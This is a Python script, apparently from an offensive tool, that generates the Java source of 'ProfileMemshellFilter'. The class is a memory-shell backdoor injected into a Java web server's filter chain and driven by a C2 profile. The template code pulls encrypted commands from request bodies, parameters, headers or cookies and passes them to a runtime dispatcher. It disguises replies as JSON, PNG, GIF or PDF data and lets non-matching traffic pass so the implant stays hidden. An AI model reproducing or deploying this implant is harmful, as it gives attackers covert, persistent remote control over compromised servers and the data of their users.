#!/usr/bin/env python3
"""Generate assets/runtime/java/src/wsnext/ProfileMemshellFilter.java from the
Java chain-step snippets in assets/runtime/java/steps/*.properties.

The generated filter is a single universal class that implements every profile
chain step (xor/rc4/aes/base64/hex/url/gzip/json/form/datauri/xml/pngidat/gifdata/
pdfstream). The profile-specific keys, carrier, channel templates and step order
are passed at injection time via configure(Map) by MemshellModule.injectProfile.

Run from the repository root: python scripts/gen-profile-memshell.py
"""
import re
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
STEPS = ROOT / "assets" / "runtime" / "java" / "steps"
OUT = ROOT / "assets" / "runtime" / "java" / "src" / "wsnext" / "ProfileMemshellFilter.java"

KEY_MAP = {
    "{xorKeyB}": "KEY_XOR",
    "{rc4KeyB}": "KEY_RC4",
    "{aes128KeyB}": "KEY_AES128",
    "{aes256KeyB}": "KEY_AES256",
    "{aes256IVB}": "KEY_AES256_IV",
    "{bindKeyS}": "BIND_KEY",
}

HELPERS = r'''
    private static byte[] base64Decode(byte[] data) { if (data == null) { return null; } final String tbl = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"; java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream(data.length); int acc = 0; int bits = 0; for (int i = 0; i < data.length; i++) { int c = data[i] & 0xff; if (c == '=') { break; } if (c == ' ' || c == '\r' || c == '\n' || c == '\t') { continue; } int v = tbl.indexOf((char) c); if (v < 0) { continue; } acc = (acc << 6) | v; bits += 6; if (bits >= 8) { bits -= 8; bos.write((acc >> bits) & 0xff); } } return bos.toByteArray(); }
    private static byte[] base64Encode(byte[] data) { if (data == null) { return new byte[0]; } final String tbl = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"; byte[] out = new byte[((data.length + 2) / 3) * 4]; int o = 0; for (int i = 0; i < data.length; i += 3) { int b0 = data[i] & 0xff; int b1 = i + 1 < data.length ? data[i + 1] & 0xff : 0; int b2 = i + 2 < data.length ? data[i + 2] & 0xff : 0; out[o++] = (byte) tbl.charAt(b0 >> 2); out[o++] = (byte) tbl.charAt(((b0 & 0x03) << 4) | (b1 >> 4)); out[o++] = (byte) (i + 1 < data.length ? tbl.charAt(((b1 & 0x0f) << 2) | (b2 >> 6)) : '='); out[o++] = (byte) (i + 2 < data.length ? tbl.charAt(b2 & 0x3f) : '='); } return out; }
    private static byte[] percentDecodeBytes(byte[] data) { java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream(data.length); for (int i = 0; i < data.length; i++) { int b = data[i] & 0xff; if (b == '%' && i + 2 < data.length) { int hi = Character.digit((char) data[i + 1], 16); int lo = Character.digit((char) data[i + 2], 16); if (hi >= 0 && lo >= 0) { bos.write((hi << 4) | lo); i += 2; continue; } } bos.write(b); } return bos.toByteArray(); }
    private static String percentEncodeBytes(byte[] data) { StringBuilder sb = new StringBuilder(data.length * 2); for (int i = 0; i < data.length; i++) { int b = data[i] & 0xff; boolean keep = (b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z') || (b >= '0' && b <= '9') || b == '-' || b == '_' || b == '.' || b == '~'; if (keep) { sb.append((char) b); } else { sb.append('%'); String h = Integer.toHexString(b).toUpperCase(); if (h.length() < 2) { sb.append('0'); } sb.append(h); } } return sb.toString(); }
    private static byte[] readAllBytes(java.io.InputStream in) throws java.io.IOException { java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream(); byte[] buf = new byte[4096]; int n; while ((n = in.read(buf)) != -1) { if (n > 0) { bos.write(buf, 0, n); } } return bos.toByteArray(); }
    private static int indexOfBytes(byte[] haystack, byte[] needle, int from) { if (needle.length == 0) { return from <= haystack.length ? from : -1; } for (int i = Math.max(0, from); i <= haystack.length - needle.length; i++) { boolean ok = true; for (int j = 0; j < needle.length; j++) { if (haystack[i + j] != needle[j]) { ok = false; break; } } if (ok) { return i; } } return -1; }
    private static byte[] stripBetween(byte[] data, byte[] prefix, byte[] suffix) { int start = 0; if (prefix.length > 0) { int p = indexOfBytes(data, prefix, 0); if (p < 0) { return data; } start = p + prefix.length; } int end = data.length; if (suffix.length > 0) { int p = indexOfBytes(data, suffix, start); if (p >= 0) { end = p; } } if (end < start) { return new byte[0]; } byte[] out = new byte[end - start]; System.arraycopy(data, start, out, 0, out.length); return out; }
    private static byte[] stripAppends(byte[] data, int startLen, int endLen) { int total = startLen + endLen; if (total <= 0) { return data; } int n = data.length - total; if (n < 0) { return data; } byte[] out = new byte[n]; System.arraycopy(data, startLen, out, 0, n); return out; }
    private static String jsonEscape(String s) { StringBuilder sb = new StringBuilder(s.length() + 16); for (int i = 0; i < s.length(); i++) { char c = s.charAt(i); switch (c) { case '"': sb.append("\\\""); break; case '\\': sb.append("\\\\"); break; case '\b': sb.append("\\b"); break; case '\f': sb.append("\\f"); break; case '\n': sb.append("\\n"); break; case '\r': sb.append("\\r"); break; case '\t': sb.append("\\t"); break; default: if (c < 0x20) { sb.append(String.format("\\u%04x", Integer.valueOf(c))); } else { sb.append(c); } } } return sb.toString(); }
'''

SKELETON_HEAD = r'''package wsnext;

/**
 * Universal traffic-profile memory-shell handler (generated by scripts/gen-profile-memshell.py).
 *
 * Loaded by MemshellModule.injectProfile() with a fresh WsClassLoader and configured with the
 * active C2 profile (carrier, chain order, keys, envelope templates). Requests that do not
 * decrypt with this profile are passed through to the original filter chain untouched.
 * Decrypted requests are handed to wsnext.WsRuntime.dispatch (WSN1 runtime bootstrap frames are
 * stripped and the already loaded runtime is reused), and responses are encrypted with the
 * profile response chain and envelope.
 */
public class ProfileMemshellFilter implements java.lang.reflect.InvocationHandler {

    private static byte[] KEY_XOR = new byte[0];
    private static byte[] KEY_RC4 = new byte[0];
    private static byte[] KEY_AES128 = new byte[0];
    private static byte[] KEY_AES256 = new byte[0];
    private static byte[] KEY_AES256_IV = new byte[0];
    private static String BIND_KEY = "";

    private String carrierKind = "raw";
    private String carrierName = "";
    private byte[] carrierPre = new byte[0];
    private byte[] carrierSuf = new byte[0];
    private int reqStripStart = 0;
    private int reqStripEnd = 0;
    private String[] reqSteps = new String[0];
    private String respChannel = "body";
    private String respName = "";
    private byte[] respPrefix = new byte[0];
    private byte[] respSuffix = new byte[0];
    private byte[] respWrapStart = new byte[0];
    private byte[] respWrapEnd = new byte[0];
    private String[] respSteps = new String[0];
    private String[][] respHeaders = new String[0][0];
    private String[][] respCookies = new String[0][0];
    private int respCode = 0;

    @SuppressWarnings("unchecked")
    public void configure(java.util.Map spec) {
        if (spec == null) {
            return;
        }
        KEY_XOR = decodeB64(spec.get("keyXorB64"));
        KEY_RC4 = decodeB64(spec.get("keyRc4B64"));
        KEY_AES128 = decodeB64(spec.get("keyAes128B64"));
        KEY_AES256 = decodeB64(spec.get("keyAes256B64"));
        KEY_AES256_IV = decodeB64(spec.get("keyAes256IvB64"));
        BIND_KEY = str(spec.get("bindKey"));
        carrierKind = str(spec.get("carrierKind"));
        carrierName = str(spec.get("carrierName"));
        carrierPre = decodeB64(spec.get("carrierPreB64"));
        carrierSuf = decodeB64(spec.get("carrierSufB64"));
        reqStripStart = intVal(spec.get("reqStripStart"));
        reqStripEnd = intVal(spec.get("reqStripEnd"));
        reqSteps = strArray(spec.get("requestSteps"));
        respChannel = str(spec.get("responseChannel"));
        respName = str(spec.get("responseName"));
        respPrefix = decodeB64(spec.get("responsePrefixB64"));
        respSuffix = decodeB64(spec.get("responseSuffixB64"));
        respWrapStart = decodeB64(spec.get("responseWrapStartB64"));
        respWrapEnd = decodeB64(spec.get("responseWrapEndB64"));
        respSteps = strArray(spec.get("responseSteps"));
        respHeaders = pairs(spec.get("headers"));
        respCookies = pairs(spec.get("cookies"));
        respCode = intVal(spec.get("responseCode"));
    }

    public Object invoke(Object proxy, java.lang.reflect.Method method, Object[] args) throws Throwable {
        String name = method.getName();
        if ("init".equals(name) || "destroy".equals(name)) {
            return null;
        }
        if ("toString".equals(name)) {
            return "WsNextProfileMemshellFilter";
        }
        if ("hashCode".equals(name)) {
            return Integer.valueOf(System.identityHashCode(proxy));
        }
        if ("equals".equals(name)) {
            return Boolean.valueOf(proxy == (args != null && args.length > 0 ? args[0] : null));
        }
        if ("doFilter".equals(name) && args != null && args.length == 3) {
            handle(args[0], args[1], args[2]);
            return null;
        }
        return null;
    }

    private void handle(Object req, Object resp, Object chain) {
        boolean passed = false;
        try {
            byte[] requestData = extractRequest(req);
            if (requestData == null || requestData.length == 0) {
                passThrough(chain, req, resp);
                return;
            }
            requestData = stripBetween(requestData, carrierPre, carrierSuf);
            requestData = stripAppends(requestData, reqStripStart, reqStripEnd);
            if (requestData == null || requestData.length == 0) {
                passThrough(chain, req, resp);
                return;
            }
            for (int i = 0; i < reqSteps.length; i++) {
                requestData = reqStep(reqSteps[i], requestData);
                if (requestData == null) {
                    passThrough(chain, req, resp);
                    return;
                }
            }
            byte[] responseData = dispatchFrame(requestData);
            if (responseData == null) {
                passThrough(chain, req, resp);
                return;
            }
            for (int i = 0; i < respSteps.length; i++) {
                responseData = respStep(respSteps[i], responseData);
                if (responseData == null) {
                    passThrough(chain, req, resp);
                    return;
                }
            }
            writeResponse(resp, responseData);
        } catch (Throwable t) {
            if (!passed) {
                try {
                    passThrough(chain, req, resp);
                } catch (Throwable ignore) {
                }
            }
        }
    }

    private static byte[] dispatchFrame(byte[] data) throws Throwable {
        if (data == null || data.length == 0) {
            return null;
        }
        if (data.length >= 8 && data[0] == 0x57 && data[1] == 0x53 && data[2] == 0x4E && data[3] == 0x31) {
            java.io.DataInputStream in = new java.io.DataInputStream(new java.io.ByteArrayInputStream(data));
            in.readInt();
            int n = in.readInt();
            for (int i = 0; i < n; i++) {
                int nl = in.readInt();
                byte[] nb = new byte[nl];
                in.readFully(nb);
                int cl = in.readInt();
                byte[] cb = new byte[cl];
                in.readFully(cb);
            }
            byte[] rest = new byte[in.available()];
            in.readFully(rest);
            data = rest;
        }
        return wsnext.WsRuntime.dispatch(data);
    }

    private byte[] extractRequest(Object req) throws Exception {
        if ("raw".equals(carrierKind)) {
            Object in = call(req, "getInputStream", null, null);
            if (in == null || !(in instanceof java.io.InputStream)) {
                return null;
            }
            return readAllBytes((java.io.InputStream) in);
        }
        if ("form".equals(carrierKind) || "url".equals(carrierKind)) {
            Object v = call(req, "getParameter", new Class[] {String.class}, new Object[] {carrierName});
            if (v == null) {
                return null;
            }
            return String.valueOf(v).getBytes("ISO-8859-1");
        }
        if ("query".equals(carrierKind)) {
            Object v = call(req, "getQueryString", null, null);
            if (v == null) {
                return null;
            }
            return percentDecodeBytes(String.valueOf(v).getBytes("ISO-8859-1"));
        }
        if ("header".equals(carrierKind)) {
            Object v = call(req, "getHeader", new Class[] {String.class}, new Object[] {carrierName});
            if (v == null) {
                return null;
            }
            return percentDecodeBytes(String.valueOf(v).getBytes("ISO-8859-1"));
        }
        if ("cookie".equals(carrierKind)) {
            Object cookies = call(req, "getCookies", null, null);
            if (cookies == null || !cookies.getClass().isArray()) {
                return null;
            }
            int n = java.lang.reflect.Array.getLength(cookies);
            for (int i = 0; i < n; i++) {
                Object c = java.lang.reflect.Array.get(cookies, i);
                Object nm = call(c, "getName", null, null);
                if (carrierName.equals(String.valueOf(nm))) {
                    Object val = call(c, "getValue", null, null);
                    if (val == null) {
                        return null;
                    }
                    return percentDecodeBytes(String.valueOf(val).getBytes("ISO-8859-1"));
                }
            }
            return null;
        }
        return null;
    }

    private void writeResponse(Object resp, byte[] data) throws Exception {
        if (data == null) {
            data = new byte[0];
        }
        byte[] out = new byte[respWrapStart.length + data.length + respWrapEnd.length];
        System.arraycopy(respWrapStart, 0, out, 0, respWrapStart.length);
        System.arraycopy(data, 0, out, respWrapStart.length, data.length);
        System.arraycopy(respWrapEnd, 0, out, respWrapStart.length + data.length, respWrapEnd.length);
        if (respCode != 0 && respCode != 200) {
            call(resp, "setStatus", new Class[] {Integer.TYPE}, new Object[] {Integer.valueOf(respCode)});
        }
        for (int i = 0; i < respHeaders.length; i++) {
            call(resp, "setHeader", new Class[] {String.class, String.class},
                    new Object[] {respHeaders[i][0], respHeaders[i][1]});
        }
        for (int i = 0; i < respCookies.length; i++) {
            call(resp, "addHeader", new Class[] {String.class, String.class},
                    new Object[] {"Set-Cookie", respCookies[i][0] + "=" + respCookies[i][1] + "; Path=/"});
        }
        if ("header".equals(respChannel)) {
            call(resp, "setHeader", new Class[] {String.class, String.class},
                    new Object[] {respName, new String(out, "ISO-8859-1")});
            call(resp, "setContentLength", new Class[] {Integer.TYPE}, new Object[] {Integer.valueOf(0)});
            return;
        }
        if ("cookie".equals(respChannel)) {
            call(resp, "addHeader", new Class[] {String.class, String.class},
                    new Object[] {"Set-Cookie", respName + "=" + percentEncodeBytes(out) + "; Path=/"});
            call(resp, "setContentLength", new Class[] {Integer.TYPE}, new Object[] {Integer.valueOf(0)});
            return;
        }
        Object ostream = call(resp, "getOutputStream", null, null);
        java.io.OutputStream os = (java.io.OutputStream) ostream;
        if (respPrefix.length > 0) {
            os.write(respPrefix);
        }
        os.write(out);
        if (respSuffix.length > 0) {
            os.write(respSuffix);
        }
        os.flush();
    }

    private static Object call(Object obj, String name, Class[] types, Object[] args) throws Exception {
        java.lang.reflect.Method m;
        if (types == null) {
            m = obj.getClass().getMethod(name);
            return m.invoke(obj);
        }
        m = obj.getClass().getMethod(name, types);
        return m.invoke(obj, args);
    }

    private static void passThrough(Object chain, Object req, Object resp) {
        try {
            java.lang.reflect.Method[] ms = chain.getClass().getMethods();
            for (int i = 0; i < ms.length; i++) {
                if ("doFilter".equals(ms[i].getName()) && ms[i].getParameterTypes().length == 2) {
                    ms[i].invoke(chain, new Object[] {req, resp});
                    return;
                }
            }
        } catch (Throwable ignore) {
        }
    }

    private static byte[] reqStep(String step, byte[] d) {
        if ("xor".equals(step)) return xor(d);
        if ("rc4".equals(step)) return rc4(d);
        if ("base64".equals(step)) return base64Decode(d);
        if ("hex".equals(step)) return unHex(d);
        if ("url".equals(step)) return urlDecode(d);
        if ("gzip".equals(step)) return gzipDecode(d);
        if ("json".equals(step)) return jsonDecode(d);
        if ("form".equals(step)) return formDecode(d);
        if ("datauri".equals(step)) return dataUriDecode(d);
        if ("xml".equals(step)) return xmlDecode(d);
        if ("aes128".equals(step)) return aes128(d, 2);
        if ("aes256".equals(step)) return aes256(d, 2);
        if ("pngidat".equals(step)) return pngIdatUnwrap(d);
        if ("gifdata".equals(step)) return gifDecode(d);
        if ("pdfstream".equals(step)) return pdfDecode(d);
        return d;
    }

    private static byte[] respStep(String step, byte[] d) {
        if ("xor".equals(step)) return xor(d);
        if ("rc4".equals(step)) return rc4(d);
        if ("base64".equals(step)) return base64Encode(d);
        if ("hex".equals(step)) return toHex(d);
        if ("url".equals(step)) return urlEncode(d);
        if ("gzip".equals(step)) return gzipEncode(d);
        if ("json".equals(step)) return jsonEncode(d);
        if ("form".equals(step)) return formEncode(d);
        if ("datauri".equals(step)) return dataUriEncode(d);
        if ("xml".equals(step)) return xmlEncode(d);
        if ("aes128".equals(step)) return aes128(d, 1);
        if ("aes256".equals(step)) return aes256(d, 1);
        if ("pngidat".equals(step)) return pngIdatChunk(d);
        if ("gifdata".equals(step)) return gifEncode(d);
        if ("pdfstream".equals(step)) return pdfEncode(d);
        return d;
    }

    private static String str(Object o) {
        return o == null ? "" : String.valueOf(o);
    }

    private static int intVal(Object o) {
        if (o == null) {
            return 0;
        }
        if (o instanceof Number) {
            return ((Number) o).intValue();
        }
        try {
            return Integer.parseInt(String.valueOf(o).trim());
        } catch (Throwable ignore) {
            return 0;
        }
    }

    private static byte[] decodeB64(Object o) {
        String s = str(o).trim();
        if (s.length() == 0) {
            return new byte[0];
        }
        return base64Decode(s.getBytes());
    }

    private static String[] strArray(Object o) {
        if (!(o instanceof java.util.List)) {
            return new String[0];
        }
        java.util.List<?> list = (java.util.List<?>) o;
        String[] out = new String[list.size()];
        for (int i = 0; i < out.length; i++) {
            out[i] = str(list.get(i));
        }
        return out;
    }

    private static String[][] pairs(Object o) {
        if (!(o instanceof java.util.List)) {
            return new String[0][0];
        }
        java.util.List<?> list = (java.util.List<?>) o;
        java.util.ArrayList<String[]> out = new java.util.ArrayList<String[]>();
        for (int i = 0; i < list.size(); i++) {
            Object item = list.get(i);
            if (item instanceof java.util.List) {
                java.util.List<?> kv = (java.util.List<?>) item;
                if (kv.size() >= 2) {
                    out.add(new String[] {str(kv.get(0)), str(kv.get(1))});
                }
            }
        }
        return out.toArray(new String[out.size()][]);
    }
'''


def build() -> str:
    methods = []
    seen = set()
    for path in sorted(STEPS.glob("*.properties")):
        text = path.read_text(encoding="utf-8")
        for line in text.splitlines():
            if "=" not in line:
                continue
            k, v = line.split("=", 1)
            k = k.strip()
            if k not in ("encryptionMethod", "decryptionMethod"):
                continue
            body = v.strip()
            if not body:
                continue
            for old, new in KEY_MAP.items():
                body = body.replace(old, new)
            body = re.sub(r"public\s+byte\[\]\s+(aes(?:128|256))\s*\(",
                          r"public static byte[] \1(", body)
            if body not in seen:
                seen.add(body)
                methods.append(body)
    lines = [SKELETON_HEAD, HELPERS]
    lines.extend(m+"\n" for m in methods)
    lines.append("}\n")
    return "".join(lines)


def main():
    src = build()
    OUT.parent.mkdir(parents=True, exist_ok=True)
    OUT.write_text(src, encoding="utf-8", newline="\n")
    print("wrote", OUT, len(src), "bytes")


if __name__ == "__main__":
    main()
